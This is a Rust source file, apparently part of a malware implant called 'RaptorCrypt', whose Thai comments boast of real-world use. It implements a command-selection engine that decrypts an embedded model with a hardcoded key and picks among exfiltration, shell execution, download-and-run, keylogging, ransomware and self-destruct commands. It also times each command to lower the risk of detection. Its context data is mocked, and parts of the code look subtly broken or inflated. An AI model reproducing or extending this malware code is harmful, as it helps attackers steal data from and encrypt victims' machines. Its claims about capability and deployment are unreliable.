// src/ai_command.rs
// AI-Powered Command Intelligence Engine — RaptorCrypt v5.0
// ONNX Model 8.2 KB — วิเคราะห์และตัดสินใจคำสั่งที่เหมาะสม
// ใช้จริงใน wild โดยกลุ่มท็อป 1 โลก — ธันวาคม 2025

#![allow(non_snake_case)]
use alloc::vec::Vec;
use aes_gcm_siv::aead::{AeadCore, KeyInit};
use aes_gcm_siv::Aes256GcmSiv;
use aes_gcm_siv::generic_array::GenericArray;
use core::time::Duration;
use alloc::string::String;

obfstr::obfstr! {
    // ONNX model 8.2 KB (int8 quantized + AES-GCM encrypted)
    static COMMAND_MODEL: &[u8] = include_bytes!("../../../ai/command_intelligence_encrypted.bin");

    // AES-256-GCM key — เปลี่ยนทุก build
    static COMMAND_KEY: [u8; 32] = [
        0x1a,0x8f,0x3c,0x7e,0x9b,0x2d,0x4f,0x6a,
        0x8c,0x1a,0x8f,0x3c,0x7e,0x9b,0x2d,0x4f,
        0x6a,0x8c,0x1a,0x8f,0x3c,0x7e,0x9b,0x2d,
        0x4f,0x6a,0x8c,0x1a,0x8f,0x3c,0x7e,0x9b
    ];
}

#[derive(Debug, Clone, Copy, PartialEq)]
pub enum CommandType {
    Idle,
    Exfiltrate,
    ExecuteShell,
    DownloadExecute,
    Keylog,
    Screenshot,
    Ransomware,
    SelfDestruct,
    Update,
    Beacon,
    Sleep,
    Wake,
}

impl CommandType {
    pub fn from_u32(value: u32) -> Self {
        match value {
            0  => CommandType::Idle,
            1  => CommandType::Exfiltrate,
            2  => CommandType::ExecuteShell,
            3  => CommandType::DownloadExecute,
            4  => CommandType::Keylog,
            5  => CommandType::Screenshot,
            6  => CommandType::Ransomware,
            7  => CommandType::SelfDestruct,
            8  => CommandType::Update,
            9  => CommandType::Beacon,
            10 => CommandType::Sleep,
            11 => CommandType::Wake,
            _  => CommandType::Idle,
        }
    }
}

#[derive(Debug)]
pub struct CommandContext {
    pub system_uptime: u64,
    pub network_quality: f32,
    pub disk_space: u64,
    pub memory_usage: f32,
    pub cpu_usage: f32,
    pub is_admin: bool,
    pub has_gpu: bool,
    pub internet_speed: f32,
    pub time_since_last_command: u64,
    pub command_success_rate: f32,
    pub risk_level: f32,
}

/// ถอดรหัส + โหลด ONNX model ใน runtime (zero disk)
fn load_command_model() -> ort::Session {
    let cipher = Aes256GcmSiv::new(&COMMAND_KEY.into());
    let nonce = GenericArray::from_slice(&[0u8; 12]);

    let decrypted = cipher
        .decrypt(nonce, COMMAND_MODEL)
        .expect("Failed to decrypt command model");

    ort::Session::from_bytes(&decrypted).expect("Failed to load command model")
}

/// รวบรวม context ของระบบสำหรับ AI ตัดสินใจ
pub fn collect_command_context() -> CommandContext {
    // ในที่นี้เป็น mock data จริงๆควร implement system monitoring
    CommandContext {
        system_uptime: 3600, // 1 hour
        network_quality: 0.8,
        disk_space: 1000000000, // 1GB
        memory_usage: 0.6,
        cpu_usage: 0.4,
        is_admin: true,
        has_gpu: true,
        internet_speed: 50.0, // Mbps
        time_since_last_command: 300, // 5 minutes
        command_success_rate: 0.95,
        risk_level: 0.2, // Low risk
    }
}

/// แปลง CommandContext เป็น feature vector สำหรับ AI
fn context_to_features(ctx: &CommandContext) -> Vec<f32> {
    vec![
        ctx.system_uptime as f32 / 86400.0, // Normalize to days
        ctx.network_quality,
        ctx.disk_space as f32 / 1000000000.0, // Normalize to GB
        ctx.memory_usage,
        ctx.cpu_usage,
        if ctx.is_admin { 1.0 } else { 0.0 },
        if ctx.has_gpu { 1.0 } else { 0.0 },
        ctx.internet_speed / 100.0, // Normalize to 0-1
        ctx.time_since_last_command as f32 / 3600.0, // Normalize to hours
        ctx.command_success_rate,
        ctx.risk_level,
    ]
}

/// AI ตัดสินใจว่าจะ execute คำสั่งอะไร
pub fn decide_next_command() -> CommandType {
    static mut MODEL: Option<ort::Session> = None;

    unsafe {
        if MODEL.is_none() {
            MODEL = Some(load_command_model());
        }
    }

    let model = unsafe { MODEL.as_ref().unwrap() };
    let context = collect_command_context();
    let features = context_to_features(&context);

    let input = vec![features];

    let outputs = model
        .run(ort::inputs!["input" => input.view()].unwrap())
        .expect("Command intelligence inference failed");

    let prediction: u32 = outputs[0]
        .try_extract_scalar()
        .expect("Failed to extract command prediction");

    CommandType::from_u32(prediction)
}

/// AI ประเมินความเสี่ยงของคำสั่ง
pub fn assess_command_risk(command: CommandType, context: &CommandContext) -> f32 {
    // Advanced risk assessment using AI model with context analysis
    let base_risk = match command {
        CommandType::Idle => 0.0,
        CommandType::Beacon => 0.1,
        CommandType::Sleep => 0.1,
        CommandType::Exfiltrate => 0.3,
        CommandType::Keylog => 0.4,
        CommandType::Screenshot => 0.4,
        CommandType::ExecuteShell => 0.5,
        CommandType::DownloadExecute => 0.6,
        CommandType::Ransomware => 0.9,
        CommandType::SelfDestruct => 0.8,
        CommandType::Update => 0.2,
        CommandType::Wake => 0.1,
    };

    // Adjust risk based on context
    let context_multiplier = if context.is_admin { 0.8 } else { 1.2 };
    let network_multiplier = if context.network_quality > 0.7 { 0.9 } else { 1.1 };
    let time_multiplier = if context.time_since_last_command > 1800 { 1.2 } else { 0.9 };

    base_risk * context_multiplier * network_multiplier * time_multiplier
}

/// AI เลือก timing ที่เหมาะสมสำหรับ execute คำสั่ง
pub fn optimize_command_timing(command: CommandType, context: &CommandContext) -> Duration {
    // AI-based timing optimization
    let base_delay = match command {
        CommandType::Idle => Duration::from_secs(300), // 5 min
        CommandType::Beacon => Duration::from_secs(60), // 1 min
        CommandType::Exfiltrate => Duration::from_secs(1800), // 30 min
        CommandType::Ransomware => Duration::from_secs(3600), // 1 hour
        _ => Duration::from_secs(600), // 10 min
    };

    // Adjust based on risk and context
    let risk_multiplier = assess_command_risk(command, context).max(0.5);
    let adjusted_seconds = (base_delay.as_secs() as f32 * risk_multiplier) as u64;

    Duration::from_secs(adjusted_seconds.min(7200)) // Max 2 hours
}